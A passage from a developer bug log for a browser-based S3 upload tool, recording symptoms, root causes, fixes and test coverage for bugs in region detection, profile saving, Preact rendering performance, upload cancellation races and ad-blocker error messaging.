Entering `https://s3.wasabisys.com` as the endpoint (Wasabi's legacy default endpoint) showed "Cannot be auto-detected for this endpoint" and displayed an empty region input, forcing the user to type the region manually.

**Root cause:**
`extractRegion` for Wasabi matched only the pattern `^s3\.([^.]+)\.wasabisys\.com$` (region embedded in subdomain, e.g. `s3.us-east-1.wasabisys.com`). The bare legacy hostname `s3.wasabisys.com` has no region segment, so the regex returned `null`. Wasabi's official documentation lists `s3.wasabisys.com` as the primary endpoint for US East 1 (Virginia), equivalent to `s3.us-east-1.wasabisys.com`.

**Fix:**
Add a special case before the regex: if the host is exactly `s3.wasabisys.com`, return `'us-east-1'`. Source: https://docs.wasabi.com/docs/what-are-the-service-urls-for-wasabi-s-different-storage-regions

**Why it wasn't caught earlier:**
The existing Wasabi test only exercised the region-in-subdomain form (`s3.us-east-1.wasabisys.com`). The bare legacy endpoint was not in the test suite and was only discovered when a user tried it in practice.

**Test case:**
`extractRegion('https://s3.wasabisys.com', PROVIDERS.WASABI)` must return `'us-east-1'`.

**Coverage:** `test/provider.test.js` — "Wasabi: bare s3.wasabisys.com resolves to us-east-1 (legacy default endpoint)".

---

## BUG-020 — Saving a profile before connecting stored empty values and cleared the form

**Date:** 2026-06-03
**Commit:** v1.13.9

**Symptom:**
Filling in the credential form and clicking "Save as profile…" appeared to work (a profile was created with the chosen name), but the saved profile contained no data. Immediately after saving, all form fields cleared, as if the form had been reset.

**Root cause:**
`handleSaveProfile` in `App.jsx` built the profile object from `credentials` state, not `liveFormData`. Since `credentials` only updates when the user connects, it was empty for a user who hadn't connected yet. The profile was saved with blank endpoint, bucket, and key ID.

The form clearing was a second consequence of the same bug: saving the profile called `setSelectedProfileId(profile.id)`, changing the `key` prop on `<CredentialForm key={selectedProfileId}>`. Preact treated this as a new component instance and remounted it with `initial={credentials}` — which was still empty — wiping everything the user had typed.

**Fix:**
`handleSaveProfile` now reads from `liveFormData` to build the profile (mapping `providerOverride` → `provider` and applying the same trim/trailing-slash cleanup as `handleSubmit`). After saving, `credentials` and `liveFormData` are both synced to the saved profile data (plus secretKey from `liveFormData`) so the remount that follows the key change initializes with the correct values.

**Why it wasn't caught earlier:**
The profile save flow was only tested in the connected state in earlier development (where `credentials` is already populated). The pre-connect save path — added in v1.13.4 when the save button was gated on `canSaveProfile` — was not exercised before shipping.

**Test case:**
A DOM-level integration test would be needed (fill form, save profile, assert profile contains correct values and form is not cleared). Not currently practical without a test renderer.

**Coverage:** No automated test (DOM-dependent). Fix verified by manual testing.

---

## BUG-021 — Page completely frozen: Firefox terminated Preact VDOM diff of 15 000+ UploadLog rows

**Date:** 2026-06-03
**Commit:** v1.14.0

**Symptom:**
After a large upload session (15 521 files in upload history), the entire page became unresponsive. Buttons did not respond. Dragging files caused the browser to try to open them instead of uploading. The tab appeared fully loaded (no spinner). Firefox DevTools console showed: `Script terminated by timeout` with a stack trace rooted in Preact's VDOM diff functions (`diffElementNodes`, `diffChildren`, `diff`) repeating dozens of frames deep, entered from the `UploadQueue` task runner (`_drain`).

**Root cause:**
`UploadQueue._drain()` dispatches upload tasks as microtasks. Each task completion called `updateItem` → `setItems` → Preact state flush. Preact flushes synchronously from within a microtask, running a full VDOM diff of the entire component tree before yielding. With 15 521 `<tr>` rows × 7 cells = 108 647 virtual nodes, each diff took several seconds of wall-clock time. Firefox's script timeout (not CPU-based, fires after ~10 s of wall-clock JS execution) fired during the diff and terminated the script. Because Preact's event delegation was in a crashed state, all subsequent clicks and drags were silently lost at the DOM level.

Compounding factor: `UploadLog` used `key={i}` (array index). When a new entry was prepended, all keys shifted by 1, forcing Preact to patch every row instead of inserting one node.

**Fix:**
- Cap `UploadLog` to render at most `MAX_DISPLAY = 200` rows (newest first). Summary stats (total bytes, error count) still computed from all loaded entries.
- Changed row key from `key={i}` (array index) to `key={e.completedAt != null ? \`${e.completedAt}_${i}\` : i}` so Preact can add/remove a single node per new entry instead of re-keying the entire list.
- Added truncation notice: "Showing most recent 200 of N uploads. Clear the log to reset."

**Why it wasn't caught earlier:**
The freeze only manifests at scale (thousands of entries). Normal testing involved small upload batches. The symptom (frozen page, browser opens files on drag) did not point to a Preact rendering issue — it looked like an event-handling or queue bug. The stack trace was the key diagnostic.

**Test case:**
Render performance regressions of this kind are not mechanically testable in the current unit suite. The cap itself is an implicit safeguard: the rendered node count is now bounded at `MAX_DISPLAY × 7` regardless of history size.

**Coverage:** No automated test. Mitigated by `MAX_DISPLAY` cap. Stable key fix is a correctness improvement that also helps.

---

## BUG-022 — UploadLog panel popped in and out during active uploads

**Date:** 2026-06-03
**Commit:** v1.14.0

**Symptom:**
While uploads were in progress, the Upload History section repeatedly disappeared and reappeared, causing the page to jump. Each time a new upload completed, the panel would flash out then back in.

**Root cause:**
`UploadLog` had a `loading` boolean state initialised to `true`. Every time `refreshKey` incremented (triggered by each upload completion via `onLogEntry`), the `useEffect` set `loading = true` before fetching from IndexedDB. The render guard `if (loading || entries.length === 0) return null` caused the component to unmount on every refresh cycle, even though entries already existed. The panel disappeared for the round-trip to IndexedDB and reappeared once data loaded.

**Fix:**
Replaced `loading` with `initialLoadDone` (starts `false`, set to `true` once on first load, never reset). The render guard became `if (!initialLoadDone || entries.length === 0) return null`. Subsequent refreshes update `entries` in place; the component stays mounted and its contents update without any unmount/remount.

**Why it wasn't caught earlier:**
Observed only when upload history was large enough to be visible while uploads were still in progress. In early testing, uploads finished before the log section rendered.

**Test case:**
A DOM-level integration test: render `UploadLog` with an initial `refreshKey`, simulate two increments in quick succession, assert the component never returns `null` between increments if entries are already present.

**Coverage:** No automated test (DOM-dependent). Fix verified by manual testing.

---

## BUG-023 — Re-dragging a cancelled folder showed all files as "Paused"

**Date:** 2026-06-03
**Commit:** v1.14.0

**Symptom:**
After cancelling an in-progress folder upload and dragging the same folder into the upload zone again, every file immediately appeared with status "Paused — resume record found" rather than starting fresh. The user had to manually click Restart on each file.

**Root cause:**
`handleCancelBatch` aborted in-flight multipart sessions via `AbortMultipartUploadCommand` but did not call `deleteResumeRecord`. The IndexedDB resume records from the original (now-cancelled) upload survived. On the re-drag, `enqueueUpload` found those stale records for each file and set status to `paused` to prompt the user for a Resume/Restart choice — the correct behaviour for a genuine interrupted session, but wrong when the session was intentionally cancelled.

**Fix:**
Added `deleteResumeRecord(...)` calls inside `handleCancelBatch` alongside the existing `AbortMultipartUploadCommand` calls — one per item that had an active or paused multipart session. Both calls are fire-and-forget (`.catch(() => {})`); failure to delete a record is non-fatal and the user can still Restart.

**Why it wasn't caught earlier:**
The cancel path was tested for single-file cancels (`handleCancel`) which always called `deleteResumeRecord`. The batch-cancel path (`handleCancelBatch`) was added later and the resume-record cleanup was not carried over.

**Test case:**
Unit test for `handleCancelBatch`: mock an item with a `resumeRecord`, call cancel, assert `deleteResumeRecord` was called. Not currently in the suite.

**Coverage:** No automated test. Fix verified by manual testing.

---

## BUG-024 — Cancel during `loadResumeRecord` async gap overwrote "aborted" status with "paused"

**Date:** 2026-06-03
**Commit:** v1.14.0

**Symptom:**
Cancelling a batch immediately after dropping files could leave some items stuck in "Paused" status even though the cancel appeared to have fired. Affected items were those where `enqueueUpload` was suspended awaiting `loadResumeRecord` at the moment `handleCancelBatch` ran.

**Root cause:**
`enqueueUpload` calls `await loadResumeRecord(...)` before checking `cancelledBatchesRef`. The function is suspended at this `await`. If `handleCancelBatch` fires during this gap — adding `batchId` to `cancelledBatchesRef` and setting in-queue items to `aborted` — the items are correctly marked. But when `loadResumeRecord` resolves, the continuation of `enqueueUpload` ran past the cancellation check (which only existed further down, inside `queueRef.current.enqueue`), reached `if (existingRecord) { updateItem(..., { status: 'paused' }) }`, and overwrote the `aborted` status set by the cancel.

**Fix:**
Added a guard immediately after the `await loadResumeRecord(...)` line:
```js
if (cancelledBatchesRef.current.has(item.batchId)) return;
```
This mirrors the guard already present inside the queued task and covers the async gap before it.

**Why it wasn't caught earlier:**
The race window is narrow (only items that happen to be suspended in the `await` at the exact moment of cancel). Reproducing it required cancelling very quickly after drop, before the IndexedDB lookup resolved.

**Test case:**
Unit test: call `enqueueUpload` with a mock `loadResumeRecord` that delays, fire `handleCancelBatch` during the delay, assert the item remains `aborted` after the delay resolves. Not currently in the suite.

**Coverage:** No automated test. Fix verified by manual testing.

---

## BUG-025 — Upload silently fails with cryptic network error when blocked by a browser extension

**Date:** 2026-06-03
**Commit:** v1.14.0

**Symptom:**
Uploading a file whose destination path matched an ad-block filter rule (e.g., `server/analytics/analytics.js`) failed immediately with status 0, time 0, and no response headers. The error displayed in Bucketer was a raw `TypeError` ("NetworkError when attempting to fetch resource.") with no indication of the cause. The user had uBlock Origin active in Firefox.

Note: this is not a bug in Bucketer's logic — the request was legitimate and correctly formed. The failure is external. It is recorded here because the UX consequence (opaque error, no recovery path surfaced) was indistinguishable from a genuine network failure.

**Root cause:**
Browser content-blocking extensions (uBlock Origin, AdBlock Plus, etc.) intercept `fetch()` calls at the browser `webRequest` API level, before the request reaches the network. The interception is silent: no CORS preflight fires, no HTTP response is returned, and the browser raises a `TypeError` with a browser-specific message. In Firefox this is "NetworkError when attempting to fetch resource."; Chrome produces "Failed to fetch"; Safari produces "Load failed". The AWS SDK receives this as an unclassified network error and rethrows it. Bucketer's error display showed the raw JSON-serialised error with no context.

The filter match that triggered this was the filename `analytics.js` in the upload path, which is a common target in EasyPrivacy and similar filter lists.

**Fix:**
Added `isBlockedByExtension(err)` to `src/lib/format.js`. It returns `true` when: the error is a `TypeError`, it has no `$metadata.httpStatusCode` (ruling out genuine HTTP responses), and its message matches one of the three browser-specific strings. When the check passes, `UploadItem` renders a yellow warning banner above the technical error detail explaining that a browser extension may have blocked the request and offering two concrete remedies: disable the extension for the page, or add the destination domain to its allowlist.

**Why it wasn't caught earlier:**
Requires both a content blocker and a file whose upload URL matches a filter rule — a combination unlikely to appear in normal development testing. The failure mode is also easy to misread as a network or CORS issue.

**Test case:**
`isBlockedByExtension` has unit tests in `format.test.js` covering the Firefox, Chrome, and Safari error strings, a TypeError with an HTTP metadata response (must not trigger), a non-TypeError with the same message (must not trigger), a real S3 error (must not trigger), and null/undefined inputs.

**Coverage:** `isBlockedByExtension` fully covered by unit tests. The banner render is DOM-dependent and verified by manual testing.

---

## BUG-026 — Profile load resets region inference: changing endpoint leaves region stale

**Date:** 2026-06-07
**Commit:** v1.15.6

**Symptom:**
After loading a saved profile (e.g. B2 `us-west-004`), changing the Endpoint URL to a different B2 region (e.g. `eu-central-003`) left the Region field stuck at the old value (`us-west-004`). The "Auto-filled from endpoint URL" hint also disappeared on load. The stale region would then be sent to the S3 client on connect, causing an authentication failure against the new endpoint.

**Root cause:**
`CredentialForm.jsx` computes `_initExtractedRegion` (what the endpoint would give for a region) only when `initial.regionOverride` is absent:

```js
const _initExtractedRegion = (() => {
  if (initial.regionOverride || !initial.endpoint) return null;  // ← bailed early
  ...
})();
```

Because `_initExtractedRegion` was always `null` when a profile stored a region, the `userEditedRef` comparison `initial.regionOverride !== _initExtractedRegion` was always `true`, marking the region as user-edited regardless of whether the stored value matched extraction. With `ue.region = true`, the `applyChange` endpoint→region inference branch was skipped on every subsequent keypress.

The comment above `userEditedRef` correctly described the *intent* ("a stored value that matches auto-extraction is treated as inferred") but the code never reached the comparison to check this.

**Fix:**
Remove `initial.regionOverride ||` from the `_initExtractedRegion` bail condition so extraction always runs when an endpoint is present. The existing comparison then correctly evaluates to `false` when the stored region matches extraction, setting `ue.region = false` and restoring inference. Also updated `_infRegion` to `true` in the matching case so the "Auto-filled from endpoint URL" hint is shown.

```js
// Before:
if (initial.regionOverride || !initial.endpoint) return null;
// After:
if (!initial.endpoint) return null;
```

```js
// Before:
_infRegion: !!(_initExtractedRegion && !initial.regionOverride),
// After:
_infRegion: !!(_initExtractedRegion &&
               (!initial.regionOverride || initial.regionOverride === _initExtractedRegion)),
```

**Why it wasn't caught earlier:**
The bug only manifests when a profile is loaded from storage (not when filling the form fresh). The inference tests in `provider.test.js` cover `extractRegion` in isolation. No test exercised the CredentialForm's `userEditedRef` initialization path with a pre-populated `regionOverride`.

**Test case:**
Structural: assert in `source-invariants.test.js` that `_initExtractedRegion` in `CredentialForm.jsx` does not include `initial.regionOverride` in its bail condition. Or integration: mount CredentialForm with `initial = { endpoint: B2_ENDPOINT, regionOverride: B2_REGION }`, simulate an endpoint change to a different B2 region, and assert the region field updates.

**Coverage:** No automated test. Fix verified by runtime observation: loading the "B2 Test" profile, changing endpoint from `us-west-004` to `eu-central-003`, confirmed region field updated to `eu-central-003` with "Auto-filled from endpoint URL" hint.

---

## BUG-027 — Post-disconnect: form is blank despite profile still highlighted

**Date:** 2026-06-07
**Commit:** v1.15.6

**Symptom:**
After disconnecting, the credential form went blank (all fields empty) even though the last-used profile remained highlighted in the profile list. Clicking the highlighted profile row had no effect — the form stayed empty. To recover, the user had to select a different profile and back, or reload the page.

**Root cause:**
`handleDisconnect` reset `credentials` state to all-empty but did not update `selectedProfileId` (intentional — the user's last profile stays selected across sessions) or `liveFormData`. The splash `CredentialForm` then mounted with `initial={empty credentials}`, showing blank fields.

The highlighted profile row was unclickable because `handleSelectProfile(id)` called `setSelectedProfileId(id)` with the same value already in state — React bails out on same-value state updates, the key (`selectedProfileId ?? 'manual'`) didn't change, and the CredentialForm wasn't remounted. `initial` prop changes don't re-initialize a component's `useState`.

**Fix:**
In `handleDisconnect`, repopulate `credentials` and `liveFormData` from the selected profile (minus secret key) instead of clearing to empty. The CredentialForm then mounts with the profile's endpoint/bucket/keyId visible; the user only needs to enter the secret key to reconnect. No behavior change for users with no saved profiles — those still see an empty form.

**Why it wasn't caught earlier:**
The bug is only observable in a live session after connecting and disconnecting. The unit and structural tests have no coverage of App-level state transitions. The pattern of "same-value setState is a no-op" is easy to miss when the component tree has just remounted (connected → disconnected transitions swap the entire layout).

**Test case:**
Integration: simulate `handleDisconnect` with a selected profile in state, assert `credentials` equals the profile data (minus secret key) and `liveFormData` matches. Or structural: assert `handleDisconnect` calls `setLiveFormData` and that `setCredentials` is not called with all-empty values when a profile is selected.

**Coverage:** No automated test. Fix verified by code review and runtime analysis.
